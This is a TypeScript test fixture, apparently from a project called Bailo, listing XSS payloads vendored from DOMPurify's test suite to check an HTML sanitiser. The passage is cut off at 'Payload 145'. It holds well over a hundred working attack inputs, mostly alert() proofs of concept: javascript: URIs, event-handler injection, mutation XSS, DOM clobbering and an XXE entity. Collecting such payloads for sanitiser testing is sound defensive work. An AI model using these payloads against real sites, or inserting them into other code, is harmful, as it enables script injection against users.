/*
 * XSS payloads vendored from DOMPurify's test suite.
 *
 * Source: https://github.com/cure53/DOMPurify/blob/c88b45ee28df64abdf8754ccf22ea9ea7939a1e6/test/fixtures/expect.mjs
 * Licence: Apache-2.0 (DOMPurify is dual licensed Apache-2.0 / MPL-2.0), Copyright cure53 and other contributors.
 *
 * Only `title` and `payload` are kept. The upstream `expected` values target DOMPurify's default configuration,
 * not Bailo's, so tests assert safety invariants instead of exact output.
 * Payloads are verbatim, with non-ASCII characters written as escapes so invisible characters stay visible.
 * See README.md in this folder for how to refresh this file.
 */

export type SanitisationPayload = {
  title: string
  payload: string
}

export const dompurifyPayloads: SanitisationPayload[] = [
  {
    title: "Don't remove data URIs from SVG images (see #205)",
    payload:
      '<svg><image id="v-146" width="500" height="500" xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="data:image/svg+xml;utf8,%3Csvg%20viewBox%3D%220%200%20100%20100%22%20height%3D%22100%22%20width%3D%22100%22%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20data-name%3D%22Layer%201%22%20id%3D%22Layer_1%22%3E%0A%20%20%3Ctitle%3ECompute%3C%2Ftitle%3E%0A%20%20%3Cg%3E%0A%20%20%20%20%3Crect%20fill%3D%22%239d5025%22%20ry%3D%229.12%22%20rx%3D%229.12%22%20height%3D%2253%22%20width%3D%2253%22%20y%3D%2224.74%22%20x%3D%2223.5%22%3E%3C%2Frect%3E%0A%20%20%20%20%3Crect%20fill%3D%22%23f58536%22%20ry%3D%229.12%22%20rx%3D%229.12%22%20height%3D%2253%22%20width%3D%2253%22%20y%3D%2222.26%22%20x%3D%2223.5%22%3E%3C%2Frect%3E%0A%20%20%3C%2Fg%3E%0A%3C%2Fsvg%3E" preserveratio="true" style="border-color: rgb(51, 51, 51); box-sizing: border-box; color: rgb(51, 51, 51); cursor: move; font-family: sans-serif; font-size: 14px; line-height: 20px; outline-color: rgb(51, 51, 51); text-size-adjust: 100%; column-rule-color: rgb(51, 51, 51); -webkit-font-smoothing: antialiased; -webkit-tap-highlight-color: rgba(0, 0, 0, 0); -webkit-text-emphasis-color: rgb(51, 51, 51); -webkit-text-fill-color: rgb(51, 51, 51); -webkit-text-stroke-color: rgb(51, 51, 51); user-select: none; vector-effect: non-scaling-stroke;"></image></svg>',
  },
  {
    title: "Don't remove data URIs from SVG images, with href attribute",
    payload:
      '<svg><image id="v-146" width="500" height="500" xmlns:xlink="http://www.w3.org/1999/xlink" href="data:image/svg+xml;utf8,%3Csvg%20viewBox%3D%220%200%20100%20100%22%20height%3D%22100%22%20width%3D%22100%22%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%20data-name%3D%22Layer%201%22%20id%3D%22Layer_1%22%3E%0A%20%20%3Ctitle%3ECompute%3C%2Ftitle%3E%0A%20%20%3Cg%3E%0A%20%20%20%20%3Crect%20fill%3D%22%239d5025%22%20ry%3D%229.12%22%20rx%3D%229.12%22%20height%3D%2253%22%20width%3D%2253%22%20y%3D%2224.74%22%20x%3D%2223.5%22%3E%3C%2Frect%3E%0A%20%20%20%20%3Crect%20fill%3D%22%23f58536%22%20ry%3D%229.12%22%20rx%3D%229.12%22%20height%3D%2253%22%20width%3D%2253%22%20y%3D%2222.26%22%20x%3D%2223.5%22%3E%3C%2Frect%3E%0A%20%20%3C%2Fg%3E%0A%3C%2Fsvg%3E" preserveratio="true" style="border-color: rgb(51, 51, 51); box-sizing: border-box; color: rgb(51, 51, 51); cursor: move; font-family: sans-serif; font-size: 14px; line-height: 20px; outline-color: rgb(51, 51, 51); text-size-adjust: 100%; column-rule-color: rgb(51, 51, 51); -webkit-font-smoothing: antialiased; -webkit-tap-highlight-color: rgba(0, 0, 0, 0); -webkit-text-emphasis-color: rgb(51, 51, 51); -webkit-text-fill-color: rgb(51, 51, 51); -webkit-text-stroke-color: rgb(51, 51, 51); user-select: none; vector-effect: non-scaling-stroke;"></image></svg>',
  },
  {
    title: "Don't remove ARIA attributes if not prohibited (see #203)",
    payload:
      '<div aria-labelledby="msg--title" role="dialog" class="msg"><button class="modal-close" aria-label="close" type="button"><i class="icon-close"></i>some button</button></div>',
  },
  {
    title: "Don't remove binary attributes if considered safe (see #168)",
    payload: '<input type=checkbox checked><input type=checkbox onclick>',
  },
  {
    title: 'Avoid over-zealous stripping of SVG filter elements (see #144)',
    payload:
      '<svg><defs><filter id="f1"><feGaussianBlur in="SourceGraphic" stdDeviation="15" /></filter></defs><rect width="90" height="90" stroke="green" stroke-width="3" fill="yellow" filter="url(#f1)" /></svg>',
  },
  {
    title: 'Keep the SVG dominant-baseline presentation attribute (see #1525)',
    payload: '<svg><text dominant-baseline="middle">x</text></svg>',
  },
  {
    title: 'Keep the SVG text-orientation presentation attribute (see #1525)',
    payload: '<svg><text text-orientation="upright">y</text></svg>',
  },
  {
    title: 'Keep the SVG pointer-events presentation attribute',
    payload: '<svg><rect pointer-events="none" width="10" height="10"/></svg>',
  },
  {
    title: 'Keep the SVG vector-effect presentation attribute (see #447)',
    payload: '<svg><circle vector-effect="non-scaling-stroke" cx="0" cy="0" r="30"/></svg>',
  },
  {
    title: 'safe usage of URI-like attribute values (see #135)',
    payload: '<b href="javascript:alert(1)" title="javascript:alert(2)"></b>',
  },
  {
    title: 'src Attributes for IMG, AUDIO, VIDEO and SOURCE (see #131)',
    payload:
      '<img src="data:,123"><audio src="data:,456"></audio><video src="data:,789"></video><source src="data:,012"><div src="data:,345">',
  },
  {
    title: 'DOM Clobbering against document.createElement() (see #47)',
    payload: '<img src=x name=createElement><img src=y id=createElement>',
  },
  {
    title: 'DOM Clobbering against an empty cookie',
    payload: '<img src=x name=cookie>',
  },
  {
    title: 'JavaScript URIs using Unicode LS/PS I',
    payload: "123<a href='\u2028javascript:alert(1)'>I am a dolphin!</a>",
  },
  {
    title: 'JavaScript URIs using Unicode LS/PS II',
    payload: "123<a href='\u2028javascript:alert(1)'>I am a dolphin too!</a>",
  },
  {
    title: 'JavaScript URIs using Unicode Whitespace',
    payload:
      "123<a href=' javascript:alert(1)'>CLICK</a><a href='&#xA0javascript:alert(1)'>CLICK</a><a href='&#x1680;javascript:alert(1)'>CLICK</a><a href='&#x180E;javascript:alert(1)'>CLICK</a><a href='&#x2000;javascript:alert(1)'>CLICK</a><a href='&#x2001;javascript:alert(1)'>CLICK</a><a href='&#x2002;javascript:alert(1)'>CLICK</a><a href='&#x2003;javascript:alert(1)'>CLICK</a><a href='&#x2004;javascript:alert(1)'>CLICK</a><a href='&#x2005;javascript:alert(1)'>CLICK</a><a href='&#x2006;javascript:alert(1)'>CLICK</a><a href='&#x2006;javascript:alert(1)'>CLICK</a><a href='&#x2007;javascript:alert(1)'>CLICK</a><a href='&#x2008;javascript:alert(1)'>CLICK</a><a href='&#x2009;javascript:alert(1)'>CLICK</a><a href='&#x200A;javascript:alert(1)'>CLICK</a><a href='&#x200B;javascript:alert(1)'>CLICK</a><a href='&#x205f;javascript:alert(1)'>CLICK</a><a href='&#x3000;javascript:alert(1)'>CLICK</a>",
  },
  {
    title: 'Image with data URI src',
    payload: '<img src=data:image/jpeg,ab798ewqxbaudbuoibeqbla>',
  },
  {
    title: 'Image with data URI src with whitespace',
    payload: '<img src="\r\ndata:image/jpeg,ab798ewqxbaudbuoibeqbla">',
  },
  {
    title: 'Image with JavaScript URI src (DoS on Firefox)',
    payload: "<img src='javascript:while(1){}'>",
  },
  {
    title: 'Link with data URI href',
    payload: '<a href=data:,evilnastystuff>clickme</a>',
  },
  {
    title: 'Simple numbers',
    payload: '123456',
  },
  {
    title: 'DOM clobbering XSS by @irsdl using attributes',
    payload: '<form onmouseover=\'alert(1)\'><input name="attributes"><input name="attributes">',
  },
  {
    title: 'DOM clobbering: getElementById',
    payload: '<img src=x name=getElementById>',
  },
  {
    title: 'DOM clobbering: location',
    payload: '<a href="#some-code-here" id="location">invisible',
  },
  {
    title: 'onclick, onsubmit, onfocus; DOM clobbering: parentNode',
    payload: '<div onclick=alert(0)><form onsubmit=alert(1)><input onfocus=alert(2) name=parentNode>123</form></div>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: nodeName',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=nodeName>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: nodeType',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=nodeType>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: children',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=children>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: attributes',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=attributes>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: removeChild',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=removeChild>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: removeAttributeNode',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=removeAttributeNode>123</form>',
  },
  {
    title: 'onsubmit, onfocus; DOM clobbering: setAttribute',
    payload: '<form onsubmit=alert(1)><input onfocus=alert(2) name=setAttribute>123</form>',
  },
  {
    title: '&gt;style&lt;',
    payload: '<style>*{color: red}</style>',
  },
  {
    title: 'HTML paragraph with text',
    payload: '<p>hello</p>',
  },
  {
    title: 'mXSS Variation I',
    payload: '<listing>&lt;img onerror="alert(1);//" src=x&gt;<t t></listing>',
  },
  {
    title: 'mXSS Variation II',
    payload: "<img src=x id/=' onerror=alert(1)//'>",
  },
  {
    title: 'Textarea and comments enabling img element',
    payload: '<textarea>@shafigullin</textarea><!--</textarea><img src=x onerror=alert(1)>-->',
  },
  {
    title: 'Img element inside noscript terminated inside comment',
    payload: '<b><noscript><!-- </noscript><img src=x onerror=alert(1) --></noscript>',
  },
  {
    title: 'Img element inside noscript terminated inside attribute',
    payload: '<b><noscript><a alt="</noscript><img src=x onerror=alert(1)>"></noscript>',
  },
  {
    title: 'Img element inside shadow DOM template',
    payload: '<body><template><s><template><s><img src=x onerror=alert(1)>@shafigullin</s></template></s></template>',
  },
  {
    title: 'Low-range-ASCII obfuscated JavaScript URI',
    payload: '<a href="\u0001java\u0003script:alert(1)">@shafigullin<a>',
  },
  {
    title: 'Img inside style inside broken option element',
    payload: '\u0001<option><style></option></select><b><img src=x onerror=alert(1)></style></option>',
  },
  {
    title: 'Iframe inside option element',
    payload: '<option><iframe></select><b><script>alert(1)</script>',
  },
  {
    title: 'Closing Iframe and option',
    payload: '</iframe></option>',
  },
  {
    title: 'Image after style to trick jQuery tag-completion',
    payload: '<b><style><style/><img src=x onerror=alert(1)>',
  },
  {
    title: 'Image after self-closing style to trick jQuery tag-completion',
    payload: '<b><style><style////><img src=x onerror=alert(1)></style>',
  },
  {
    title: 'MathML example',
    payload:
      '<math xmlns="http://www.w3.org/1998/Math/MathML" display="block">\n  <mrow>\n    <menclose notation="box"><mi>a</mi></menclose><mo>,</mo>\n    <menclose notation="box"><mi mathcolor="#FF0000">a</mi></menclose><mo>,</mo>\n    <menclose notation="box" mathcolor="#FF0000"><mi>a</mi></menclose><mo>,</mo>\n    <menclose notation="box" mathbackground="#80FF80"><mi mathcolor="#FF0000">a</mi></menclose><mo>,</mo>\n    <menclose notation="box" mathcolor="#FF0000" mathbackground="#80FF80"><mi>a</mi></menclose><mo>,</mo>\n    <menclose notation="box"><mi mathbackground="#80FF80">a</mi></menclose>\n  </mrow>\n</math>',
  },
  {
    title: 'DOM clobbering attack using name=body',
    payload: '<image name=body><image name=adoptNode>@mmrupp<image name=firstElementChild><svg onload=alert(1)>',
  },
  {
    title: 'Special escapes in protocol handler for XSS in Blink',
    payload: '<a href="\u0001java\u0003script:alert(1)">@shafigullin<a>',
  },
  {
    title: 'DOM clobbering attack using activeElement',
    payload: '<image name=activeElement><svg onload=alert(1)>',
  },
  {
    title: 'DOM clobbering attack using name=body and injecting SVG + keygen',
    payload: '<image name=body><img src=x><svg onload=alert(1); autofocus>, <keygen onfocus=alert(1); autofocus>',
  },
  {
    title: 'Bypass using multiple unknown attributes',
    payload: '<div onmouseout="javascript:alert(/superevr/)" x=yscript: n>@superevr</div>',
  },
  {
    title: 'Bypass using event handlers and unknown attributes',
    payload: '<button remove=me onmousedown="javascript:alert(1);" onclick="javascript:alert(1)" >@giutro',
  },
  {
    title: 'Bypass using DOM bugs when dealing with JS URIs in arbitrary attributes',
    payload: '<a href="javascript:123" onclick="alert(1)">CLICK ME (bypass by @shafigullin)</a>',
  },
  {
    title: 'Bypass using DOM bugs when dealing with JS URIs in arbitrary attributes (II)',
    payload: '<isindex x="javascript:" onmouseover="alert(1)" label="variation of bypass by @giutro">',
  },
  {
    title: 'Bypass using unknown attributes III',
    payload: '<div wow=removeme onmouseover=alert(1)>text',
  },
  {
    title: 'Bypass using unknown attributes IV',
    payload: '<input x=javascript: autofocus onfocus=alert(1)><svg id=1 onload=alert(1)></svg>',
  },
  {
    title: 'Bypass using unknown attributes V',
    payload: '<isindex src="javascript:" onmouseover="alert(1)" label="bypass by @giutro" />',
  },
  {
    title: 'Bypass using JS URI in href',
    payload: '<a href="javascript:123" onclick="alert(1)">CLICK ME (bypass by @shafigullin)</a>',
  },
  {
    title: 'Payload 60',
    payload: '<form action="javasc\nript:alert(1)"><button>XXX</button></form>',
  },
  {
    title: 'Payload 61',
    payload:
      '<div id="1"><form id="foobar"></form><button form="foobar" formaction="javascript:alert(1)">X</button>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 62',
    payload:
      '<div id="2"><meta charset="x-imap4-modified-utf7">&ADz&AGn&AG0&AEf&ACA&AHM&AHI&AGO&AD0&AGn&ACA&AG8Abg&AGUAcgByAG8AcgA9AGEAbABlAHIAdAAoADEAKQ&ACAAPABi//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 63',
    payload:
      '<div id="3"><meta charset="x-imap4-modified-utf7">&<script&S1&TS&1>alert&A7&(1)&R&UA;&&<&A9&11/script&X&>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 64',
    payload:
      '<div id="4">0?<script>Worker("#").onmessage=function(_)eval(_.data)</script> :postMessage(importScripts(\'data:;base64,cG9zdE1lc3NhZ2UoJ2FsZXJ0KDEpJyk\'))//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 65',
    payload:
      "<div id=\"5\"><script>crypto.generateCRMFRequest('CN=0',0,0,null,'alert(5)',384,null,'rsa-dual-use')</script>//[\"'`-->]]>]</div>",
  },
  {
    title: 'Payload 66',
    payload: '<div id="6"><script>({set/**/$($){_/**/setter=$,_=1}}).$=alert</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 67',
    payload: '<div id="7"><input onfocus=alert(7) autofocus>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 68',
    payload: '<div id="8"><input onblur=alert(8) autofocus><input autofocus>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 69',
    payload:
      '<div id="9"><a style="-o-link:\'javascript:alert(9)\';-o-link-source:current">X</a>//["\'`-->]]>]</div>\n\n<div id="10"><video poster=javascript:alert(10)//></video>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 70',
    payload:
      '<div id="11"><svg xmlns="http://www.w3.org/2000/svg"><g onload="javascript:alert(11)"></g></svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 71',
    payload:
      '<div id="12"><body onscroll=alert(12)><br><br><br><br><br><br>...<br><br><br><br><input autofocus>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 72',
    payload:
      '<div id="13"><x repeat="template" repeat-start="999999">0<y repeat="template" repeat-start="999999">1</y></x>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 73',
    payload: '<div id="14"><input pattern=^((a+.)a)+$ value=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 74',
    payload: '<div id="15"><script>({0:#0=alert/#0#/#0#(0)})</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 75',
    payload: '<div id="16">X<x style=`behavior:url(#default#time2)` onbegin=`alert(16)` >//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 76',
    payload: '<div id="17"><?xml-stylesheet href="javascript:alert(17)"?><root/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 77',
    payload: '<div id="18"><script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 78',
    payload:
      '<div id="19"><meta charset="x-mac-farsi">\u00bcscript \u00bealert(19)//\u00bc/script \u00be//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 79',
    payload:
      '<div id="20"><script>ReferenceError.prototype.__defineGetter__(\'name\', function(){alert(20)}),x</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 80',
    payload:
      '<div id="21"><script>Object.__noSuchMethod__ = Function,[{}][0].constructor._(\'alert(21)\')()</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 81',
    payload: '<div id="22"><input onblur=focus() autofocus><input>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 82',
    payload:
      '<div id="23"><form id=foobar onforminput=alert(23)><input></form><button form=test onformchange=alert(2)>X</button>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 83',
    payload:
      '<div id="24">1<set/xmlns=`urn:schemas-microsoft-com:time` style=`behAvior:url(#default#time2)` attributename=`innerhtml` to=`<img/src="x"onerror=alert(24)>`>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 84',
    payload: '<div id="25"><script src="#">{alert(25)}</script>;1//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 85',
    payload:
      '<div id="26">+ADw-html+AD4APA-body+AD4APA-div+AD4-top secret+ADw-/div+AD4APA-/body+AD4APA-/html+AD4-.toXMLString().match(/.*/m),alert(RegExp.input);//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 86',
    payload:
      '<div id="27"><style>p[foo=bar{}*{-o-link:\'javascript:alert(27)\'}{}*{-o-link-source:current}*{background:red}]{background:green};</style>//["\'`-->]]>]</div><div id="28">1<animate/xmlns=urn:schemas-microsoft-com:time style=behavior:url(#default#time2)  attributename=innerhtml values=<img/src="."onerror=alert(28)>>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 87',
    payload: '<div id="29"><link rel=stylesheet href=data:,*%7bx:expression(alert(29))%7d//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 88',
    payload: '<div id="30"><style>@import "data:,*%7bx:expression(alert(30))%7D";</style>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 89',
    payload: '<div id="31"><frameset onload=alert(31)>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 90',
    payload: '<div id="32"><table background="javascript:alert(32)"></table>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 91',
    payload:
      '<div id="33"><a style="pointer-events:none;position:absolute;"><a style="position:absolute;" onclick="alert(33);">XXX</a></a><a href="javascript:alert(2)">XXX</a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 92',
    payload:
      '<div id="34">1<vmlframe xmlns=urn:schemas-microsoft-com:vml style=behavior:url(#default#vml);position:absolute;width:100%;height:100% src=test.vml#xss></vmlframe>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 93',
    payload:
      '<div id="35">1<a href=#><line xmlns=urn:schemas-microsoft-com:vml style=behavior:url(#default#vml);position:absolute href=javascript:alert(35) strokecolor=white strokeweight=1000px from=0 to=1000 /></a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 94',
    payload:
      '<div id="36"><a style="behavior:url(#default#AnchorClick);" folder="javascript:alert(36)">XXX</a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 95',
    payload: '<div id="37"><!--<img src="--><img src=x onerror=alert(37)//">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 96',
    payload:
      '<div id="38"><comment><img src="</comment><img src=x onerror=alert(38)//">//["\'`-->]]>]</div><div id="39"><!-- up to Opera 11.52, FF 3.6.28 -->',
  },
  {
    title: 'Payload 97',
    payload: '<![><img src="]><img src=x onerror=alert(39)//">',
  },
  {
    title: 'Payload 98',
    payload:
      '<!-- IE9+, FF4+, Opera 11.60+, Safari 4.0.4+, GC7+  -->\n<svg><![CDATA[><image xlink:href="]]><img src=x onerror=alert(2)//"></svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 99',
    payload: '<div id="40"><style><img src="</style><img src=x onerror=alert(40)//">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 100',
    payload: '<div id="41"><li style=list-style:url() onerror=alert(41)></li>',
  },
  {
    title: 'Payload 101',
    payload:
      '<div style=content:url(data:image/svg+xml,%3Csvg/%3E);visibility:hidden onload=alert(41)></div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 102',
    payload:
      '<div id="42"><head><base href="javascript://"/></head><body><a href="/. /,alert(42)//#">XXX</a></body>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 103',
    payload: '<div id="43"><?xml version="1.0" standalone="no"?>',
  },
  {
    title: 'Payload 104',
    payload:
      '<html xmlns="http://www.w3.org/1999/xhtml">\n<head>\n<style type="text/css">\n@font-face {font-family: y; src: url("font.svg#x") format("svg");} body {font: 100px "y";}\n</style>\n</head>\n<body>Hello</body>\n</html>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 105',
    payload: '<div id="44"><style>*[{}@import\'test.css?]{color: green;}</style>X//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 106',
    payload: '<div id="45"><div style="font-family:\'foo[a];color:red;\';">XXX</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 107',
    payload: '<div id="46"><div style="font-family:foo}color=red;">XXX</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 108',
    payload:
      '<div id="47"><svg xmlns="http://www.w3.org/2000/svg"><script>alert(47)</script></svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 109',
    payload: '<div id="48"><SCRIPT FOR=document EVENT=onreadystatechange>alert(48)</SCRIPT>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 110',
    payload:
      '<div id="49"><OBJECT CLASSID="clsid:333C7BC4-460F-11D0-BC04-0080C7055A83"><PARAM NAME="DataURL" VALUE="javascript:alert(49)"></OBJECT>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 111',
    payload:
      '<div id="50"><object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 112',
    payload:
      '<div id="51"><embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></embed>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 113',
    payload:
      '<div id="52"><x style="behavior:url(test.sct)">//["\'`-->]]>]</div><div id="53"><xml id="xss" src="test.htc"></xml>',
  },
  {
    title: 'Payload 114',
    payload: '<label dataformatas="html" datasrc="#xss" datafld="payload"></label>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 115',
    payload:
      "<div id=\"54\"><script>[{'a':Object.prototype.__defineSetter__('b',function(){alert(arguments[0])}),'b':['secret']}]</script>//[\"'`-->]]>]</div>",
  },
  {
    title: 'Payload 116',
    payload: '<div id="55"><video><source onerror="alert(55)">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 117',
    payload: '<div id="56"><video onerror="alert(56)"><source></source></video>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 118',
    payload: '<div id="57"><b <script>alert(57)//</script>0</script></b>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 119',
    payload: '<div id="58"><b><script<b></b><alert(58)</script </b></b>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 120',
    payload:
      '<div id="59"><div id="div1"><input value="``onmouseover=alert(59)"></div> <div id="div2"></div><script>document.getElementById("div2").innerHTML = document.getElementById("div1").innerHTML;</script>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 121',
    payload: '<div id="60"><div style="[a]color[b]:[c]red">XXX</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 122',
    payload:
      "<div id=\"62\"><!-- IE 6-8 -->\n<x '=\"foo\"><x foo='><img src=x onerror=alert(62)//'>\n<!-- IE 6-9 -->\n<! '=\"foo\"><x foo='><img src=x onerror=alert(2)//'>\n<? '=\"foo\"><x foo='><img src=x onerror=alert(3)//'>//[\"'`-->]]>]</div>",
  },
  {
    title: 'Payload 123',
    payload:
      '<div id="63"><embed src="javascript:alert(63)"></embed> // O10.10\u2193, OM10.0\u2193, GC6\u2193, FF\n<img src="javascript:alert(2)">\n<image src="javascript:alert(2)"> // IE6, O10.10\u2193, OM10.0\u2193\n<script src="javascript:alert(3)"></script> // IE6, O11.01\u2193, OM10.1\u2193//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 124',
    payload:
      '<div id="64"><!DOCTYPE x[<!ENTITY x SYSTEM "http://html5sec.org/test.xxe">]><y>&x;</y>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 125',
    payload:
      '<div id="65"><svg onload="javascript:alert(65)" xmlns="http://www.w3.org/2000/svg"></svg>//["\'`-->]]>]</div><div id="66"><?xml version="1.0"?>',
  },
  {
    title: 'Payload 126',
    payload:
      '<?xml-stylesheet type="text/xsl" href="data:,%3Cxsl:transform version=\'1.0\' xmlns:xsl=\'http://www.w3.org/1999/XSL/Transform\' id=\'xss\'%3E%3Cxsl:output method=\'html\'/%3E%3Cxsl:template match=\'/\'%3E%3Cscript%3Ealert(66)%3C/script%3E%3C/xsl:template%3E%3C/xsl:transform%3E"?>\n<root/>//["\'`-->]]>]</div>\n<div id="67"><!DOCTYPE x [\n    <!ATTLIST img xmlns CDATA "http://www.w3.org/1999/xhtml" src CDATA "xx"\n onerror CDATA "alert(67)"\n onload CDATA "alert(2)">\n]><img />//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 127',
    payload:
      '<div id="68"><doc xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:html="http://www.w3.org/1999/xhtml">\n    <html:style /><x xlink:href="javascript:alert(68)" xlink:type="simple">XXX</x>\n</doc>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 128',
    payload:
      '<div id="69"><card xmlns="http://www.wapforum.org/2001/wml"><onevent type="ontimer"><go href="javascript:alert(69)"/></onevent><timer value="1"/></card>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 129',
    payload: '<div id="70"><div style=width:1px;filter:glow onfilterchange=alert(70)>x</div>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 130',
    payload: '<div id="71"><// style=x:expression\u00028alert(71)\u00029>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 131',
    payload: '<div id="72"><form><button formaction="javascript:alert(72)">X</button>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 132',
    payload: '<div id="73"><event-source src="event.php" onload="alert(73)">//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 133',
    payload:
      '<div id="74"><a href="javascript:alert(74)"><event-source src="data:application/x-dom-event-stream,Event:click%0Adata:XXX%0A%0A" /></a>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 134',
    payload: '<div id="75"><script<{alert(75)}/></script </>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 135',
    payload:
      '<div id="76"><?xml-stylesheet type="text/css"?><!DOCTYPE x SYSTEM "test.dtd"><x>&x;</x>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 136',
    payload:
      '<div id="77"><?xml-stylesheet type="text/css"?><root style="x:expression(alert(77))"/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 137',
    payload:
      '<div id="78"><?xml-stylesheet type="text/xsl" href="#"?><img xmlns="x-schema:test.xdr"/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 138',
    payload: '<div id="79"><object allowscriptaccess="always" data="x"></object>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 139',
    payload:
      '<div id="80"><style>*{x:\uff45\uff58\uff50\uff52\uff45\uff53\uff53\uff49\uff4f\uff4e(alert(80))}</style>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 140',
    payload:
      '<div id="81"><x xmlns:xlink="http://www.w3.org/1999/xlink" xlink:actuate="onLoad" xlink:href="javascript:alert(81)" xlink:type="simple"/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 141',
    payload:
      '<div id="82"><?xml-stylesheet type="text/css" href="data:,*%7bx:expression(write(2));%7d"?>//["\'`-->]]>]</div><div id="83"><x:template xmlns:x="http://www.wapforum.org/2001/wml"  x:ontimer="$(x:unesc)j$(y:escape)a$(z:noecs)v$(x)a$(y)s$(z)cript$x:alert(83)"><x:timer value="1"/></x:template>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 142',
    payload:
      '<div id="84"><x xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" ev:handler="javascript:alert(84)//#x"/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 143',
    payload:
      '<div id="85"><x xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" ev:handler="test.evt#x"/>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 144',
    payload:
      '<div id="86"><body oninput=alert(86)><input autofocus>//["\'`-->]]>]</div><div id="87"><svg xmlns="http://www.w3.org/2000/svg">\n<a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(87)"><rect width="1000" height="1000" fill="white"/></a>\n</svg>//["\'`-->]]>]</div>',
  },
  {
    title: 'Payload 145',
    payload:
